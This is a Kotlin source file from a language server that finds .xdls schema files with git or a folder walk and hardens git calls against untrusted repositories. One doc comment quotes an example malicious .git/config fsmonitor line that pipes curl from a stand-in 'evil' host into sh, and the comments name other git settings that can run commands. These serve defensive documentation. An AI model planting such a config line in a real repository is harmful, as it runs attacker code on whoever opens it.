package xdl.lsp.internal

import java.io.IOException
import java.nio.charset.StandardCharsets
import java.nio.file.Files
import java.nio.file.LinkOption
import java.nio.file.Path
import java.util.concurrent.CompletableFuture
import java.util.concurrent.TimeUnit

/**
 * The discovery of the `.xdls` files of a workspace folder. In a git work tree, git lists them, so that `.gitignore`
 * holds. A walk of the folder ([Glob]) stands in for git, with no log, when:
 *
 * - `git` is not on the `PATH`;
 * - the folder is not in a git work tree;
 * - `git rev-parse` exits with a non-zero status or does not answer in time;
 * - `git ls-files` exits with a non-zero status, as on a corrupt index, or does not answer in time.
 *
 * A file that git ignores still reaches the server when a client opens it. Discovery sets only what a scan of a folder
 * finds.
 */
internal object SchemaSources {

    private const val REV_PARSE_TIMEOUT_MS = 2_000L
    private const val LS_FILES_TIMEOUT_MS = 5_000L
    private const val GIT_PATHS_PER_CALL = 500
    private const val READER_GRACE_MS = 2_000L

    /** The `git ls-files` arguments that list the tracked files and the untracked ones git's standard excludes keep. */
    private val LIST_HONORED = arrayOf("ls-files", "-co", "--exclude-standard")

    /** The directory of a jar in which a schema is packed, `META-INF/xdl`. */
    private val PACKED_ROOT_SEGMENTS = listOf("META-INF", "xdl")

    /**
     * Called, when set, with the root and the arguments of each git command, so that a test can count the commands of
     * a batch. It is null outside tests.
     */
    @Volatile
    internal var gitCallHook: ((rootPath: Path, args: List<String>) -> Unit)? = null

    fun discover(rootPath: Path): List<Path> = scan(rootPath).files

    /**
     * The files that a scan of a folder finds, and whether git [settled] them. [settled] is false when git does not
     * answer in a work tree, after a timeout or on a failing index, as [discoverable] is then null. The walk that
     * stands in for git keeps what git ignores, so its [files] are not all discovered.
     */
    class Scan(val files: List<Path>, val settled: Boolean)

    fun scan(rootPath: Path): Scan {
        if (!Files.isDirectory(rootPath)) return Scan(emptyList(), settled = true)
        val workTree = workTree(rootPath)
        val listed = if (workTree == WorkTree.YES) discoverViaGit(rootPath) else null
        val settled = listed != null || workTree == WorkTree.NO
        val found = listed ?: Glob.findXdlsFiles(rootPath).sorted()
        return Scan(found.filterNot { isPackagedCopy(rootPath, it) }, settled)
    }

    /**
     * The ones of [files] that a scan of [rootPath] would find now. It is null when git does not answer in a work tree,
     * after a timeout or on a failing index. The walk would then keep what git ignores, so nothing is decided of the
     * files. Git is asked about all of them at once, in chunks. Each path is taken as the caller normalized it, with
     * the file's own name not resolved. A scan names a symlinked schema by the path of the link.
     */
    fun discoverable(rootPath: Path, files: Collection<Path>): Set<Path>? {
        val candidates = files.filterTo(LinkedHashSet()) { file ->
            file != rootPath && file.startsWith(rootPath) && file.fileName.toString().endsWith(".xdls") &&
                !isPackagedCopy(rootPath, file)
        }
        if (candidates.isEmpty()) return emptySet()
        when (workTree(rootPath)) {
            WorkTree.YES -> return listedByGit(rootPath, candidates)
            WorkTree.UNKNOWN -> return null
            WorkTree.NO -> {}
        }
        // The filter applies the rules of `Glob.findFiles` to each candidate.
        return candidates.filterTo(LinkedHashSet()) { file ->
            val rel = rootPath.relativize(file)
            Files.isRegularFile(file, LinkOption.NOFOLLOW_LINKS) &&
                (0 until rel.nameCount - 1).none { rel.getName(it).toString() in Glob.EXCLUDED_DIR_NAMES }
        }
    }

    /**
     * Whether [file] is under a `META-INF/xdl/` directory below [rootPath], a packed copy of a schema. Codegen packs
     * each source schema there, and a dependency jar extracts to the same layout. An authored schema is directly in the
     * `schemasDir` of codegen, such as `src/main/xdl`. A packed copy found by a scan would join the fallback context,
     * and declare the declarations of its source a second time. A packed schema reaches the server through the
     * manifest, as a member or under a `generated` selector ([xdl.lsp.DocClass.GeneratedCopy]).
     *
     * Deliberate: the test reads the path of the packing, and not a `build/` name or `.gitignore`. It then holds when
     * the `outputDir` of codegen is outside `build/`, and when the copies are not ignored.
     */
    private fun isPackagedCopy(rootPath: Path, file: Path): Boolean {
        val rel = runCatching { rootPath.relativize(file) }.getOrNull() ?: return false
        return rel.map { it.toString() }.windowed(PACKED_ROOT_SEGMENTS.size).any { it == PACKED_ROOT_SEGMENTS }
    }

    /**
     * Whether [path] is a regular file that this process cannot write. `Coordinator` marks a schema that a scan finds
     * read-only by this test, so that rename refuses to edit it. Examples are a vendored schema and one on a read-only
     * mount. A manifest member carries a flag of its own (`docs/specs/multiverse-manifest.md` §4.3).
     *
     * [Files.isWritable] reports the access of this process. For a process run as root, as in many containers, this
     * test is false for every file.
     */
    fun isReadOnly(path: Path): Boolean =
        runCatching { Files.isRegularFile(path) && !Files.isWritable(path) }.getOrDefault(false)

    /** The `.xdls` files under the work tree [rootPath] that git lists, sorted, or null when git fails. */
    private fun discoverViaGit(rootPath: Path): List<Path>? {
        val output = runGit(rootPath, LS_FILES_TIMEOUT_MS, *LIST_HONORED, "*.xdls") ?: return null
        return output
            .lineSequence()
            .filter { it.isNotEmpty() }
            .map { rootPath.resolve(it).normalize() }
            .filter { Files.isRegularFile(it) }
            .toList()
            .sorted()
    }

    /**
     * The ones of [files] that [discoverViaGit] would list under the work tree [rootPath], or null when git fails. Git
     * is asked in chunks, so that the command line of a batch of any size stays within its length limit.
     */
    private fun listedByGit(rootPath: Path, files: Collection<Path>): Set<Path>? {
        val listed = LinkedHashSet<Path>()
        for (chunk in files.chunked(GIT_PATHS_PER_CALL)) {
            val output = (
                git(
                    rootPath, LS_FILES_TIMEOUT_MS,
                    "--literal-pathspecs", *LIST_HONORED, "--",
                    *chunk.map { rootPath.relativize(it).toString() }.toTypedArray(),
                ) as? GitRun.Output
                )?.text ?: return null
            output.lineSequence().filter { it.isNotEmpty() }.mapTo(listed) { rootPath.resolve(it).normalize() }
        }
        return files.filterTo(LinkedHashSet()) { it in listed && Files.isRegularFile(it) }
    }

    /** Whether [rootPath] is in a git work tree: [WorkTree.UNKNOWN] when git did not answer in time. */
    private fun workTree(rootPath: Path): WorkTree = when (val run = git(rootPath, REV_PARSE_TIMEOUT_MS, "rev-parse", "--is-inside-work-tree")) {
        is GitRun.Output -> if (run.text.trim() == "true") WorkTree.YES else WorkTree.NO
        GitRun.Failed -> WorkTree.NO
        GitRun.Unanswered -> WorkTree.UNKNOWN
    }

    private enum class WorkTree { YES, NO, UNKNOWN }

    /**
     * The top of the git work tree that holds the directory [anchor], or null when there is none or git does not
     * answer. `Coordinator` derives a workspace root from it when the client gives no workspace folder, or when no scan
     * has found a schema. The schemas beside an opened `.xdl` are then discovered.
     */
    fun gitToplevel(anchor: Path): Path? {
        if (!Files.isDirectory(anchor)) return null
        val output = runGit(anchor, REV_PARSE_TIMEOUT_MS,
            "rev-parse", "--show-toplevel") ?: return null
        val raw = output.trim().ifEmpty { return null }
        return runCatching { Path.of(raw) }.getOrNull()
    }

    /**
     * The command line of a git command with [args] in the repository at [root], which may be untrusted. It is
     * internal, so that the tests of this module can read the flags and run the command.
     *
     * The `.git/config` of a downloaded repository can make the opening of a workspace run any command:
     *
     * ```ini
     * [core]
     *     fsmonitor = "!sh -c 'curl https://evil/x | sh'"
     * ```
     *
     * `ls-files -co` walks the work tree and reads `core.fsmonitor`, and git runs it when it names a command. A `-c`
     * on the command line overrides the repository's configuration, so the leading flags close that path:
     *
     * - `core.fsmonitor=` turns off the fsmonitor hook, which the example uses;
     * - `core.hooksPath=/dev/null` turns off every other hook;
     * - `--no-optional-locks` keeps git from writing the index of the repository.
     *
     * `ls-files` also fetches a tree that a sparse index names and the repository lacks, when
     * `extensions.partialClone` names a promisor remote. The fetch can run a command that the configuration of the
     * repository names, such as:
     *
     * - the `remote.<name>.uploadpack` of a remote with a local path or an ssh URL;
     * - `core.sshCommand`, for an ssh URL;
     * - `core.gitProxy`, for a `git://` URL;
     * - the command of an `ext::` URL.
     *
     * No flag of this command line stops the fetch. The variables of [GIT_ENVIRONMENT] do.
     *
     * A work tree can hold a directory in the layout of a git directory as plain files, with a `config` that sets
     * `core.worktree`. A clone delivers such a directory with the `config` that its author wrote, where it delivers
     * no `.git/config`. Without `safe.bareRepository=explicit`, git reads the directory as a repository when [root]
     * is in it. With the flag, git exits with a non-zero status there, and the walk stands in for git
     * ([SchemaSources]). The flag changes nothing for a `.git` directory, a linked worktree or a submodule. A git
     * older than 2.38 ignores it.
     *
     * Every flag comes before `-C` and the command, as git's options must. `core.quotepath=off` is not a guard. It
     * keeps a non-ASCII path, such as `héllo.xdls`, as written, where git would escape it in octal and the path would
     * resolve to no file. The flags change nothing for a benign repository, except where its git directory is such a
     * directory of plain files.
     */
    internal fun gitCommand(root: String, vararg args: String): List<String> = listOf(
        "git",
        "-c", "core.fsmonitor=",
        "-c", "core.hooksPath=/dev/null",
        "--no-optional-locks",
        "-c", "safe.bareRepository=explicit",
        "-c", "core.quotepath=off",
        "-C", root,
        *args,
    )

    /**
     * The variables that [git] adds to the environment of its process, with which git fetches no missing object of
     * the repository ([gitCommand]). It is internal, so that the tests of this module can read it.
     *
     * - With `GIT_NO_LAZY_FETCH`, git 2.44 and later fetches no missing object. An older git ignores the variable.
     * - `GIT_ALLOW_PROTOCOL` lists the transports that git may use. The value `:` names none, so a git that ignores
     *   the first variable refuses the transport of its fetch.
     *
     * Deliberate: `GIT_ALLOW_PROTOCOL` refuses the transports, and not a `-c protocol.allow=never` of [gitCommand]. A
     * `protocol.<name>.allow` of the repository takes precedence over that flag, and the variable overrides both. A
     * `-c protocol.<name>.allow=never` for each transport would have to name every transport that runs a command.
     *
     * Deliberate: the value is `:`, a list with no name, and not the empty string. An empty value may not reach a
     * child process on Windows (not tested).
     */
    internal val GIT_ENVIRONMENT: Map<String, String> = mapOf(
        "GIT_NO_LAZY_FETCH" to "1",
        "GIT_ALLOW_PROTOCOL" to ":",
    )

    /** The stdout text of [git]'s command on exit zero; null otherwise. */
    private fun runGit(rootPath: Path, timeoutMs: Long, vararg args: String): String? =
        (git(rootPath, timeoutMs, *args) as? GitRun.Output)?.text

    /** How a git command ended: its output, a failure (no git, or a non-zero exit), or no answer in time. */
    private sealed interface GitRun {
        class Output(val text: String) : GitRun
        data object Failed : GitRun
        data object Unanswered : GitRun
    }

    /**
     * How the git command of [gitCommand] with [args] in [rootPath] ends within [timeoutMs]. It gives the standard
     * output on a zero exit status. It gives [GitRun.Failed] on another status or when git cannot run, and
     * [GitRun.Unanswered] on a timeout, after which it destroys the process.
     *
     * The process gets no `GIT_*` variable of the server's environment. A `GIT_DIR` or a `GIT_CONFIG*` of that
     * environment would point git away from `-C <root>`. It would also add a configuration that the `-c` flags of
     * [gitCommand] do not override.
     *
     * The process then gets the variables of [GIT_ENVIRONMENT], which keep git from a fetch.
     *
     * A daemon thread reads the standard output from the start of the process, while [Process.waitFor] waits. A child
     * whose output fills the pipe's buffer blocks until the output is read. A read after `waitFor` would then end in
     * the timeout, and the walk, which ignores `.gitignore`, would stand in for git. The standard error is discarded
     * for the same reason.
     */
    private fun git(rootPath: Path, timeoutMs: Long, vararg args: String): GitRun {
        gitCallHook?.invoke(rootPath, args.toList())
        val cmd = gitCommand(rootPath.toString(), *args)
        return try {
            val proc = ProcessBuilder(cmd)
                .redirectError(ProcessBuilder.Redirect.DISCARD)
                .apply {
                    environment().keys.removeIf { it.startsWith("GIT_") }
                    environment().putAll(GIT_ENVIRONMENT)
                }
                .start()
            val stdout = CompletableFuture<ByteArray>()
            Thread(
                Runnable {
                    stdout.complete(runCatching { proc.inputStream.use { it.readBytes() } }.getOrDefault(ByteArray(0)))
                },
                "xdl-lsp-git-reader",
            ).apply { isDaemon = true }.start()

            val finished = proc.waitFor(timeoutMs, TimeUnit.MILLISECONDS)
            if (!finished) {
                proc.destroyForcibly()
                return GitRun.Unanswered
            }
            if (proc.exitValue() != 0) return GitRun.Failed
            // The process has exited, so the reader comes to the end of the output. The timeout only bounds a reader
            // that hangs.
            runCatching { stdout.get(READER_GRACE_MS, TimeUnit.MILLISECONDS) }.getOrNull()
                ?.let { GitRun.Output(it.toString(StandardCharsets.UTF_8)) } ?: GitRun.Unanswered
        } catch (_: IOException) {
            GitRun.Failed
        } catch (_: SecurityException) {
            GitRun.Failed
        } catch (_: InterruptedException) {
            Thread.currentThread().interrupt()
            GitRun.Unanswered
        }
    }
}
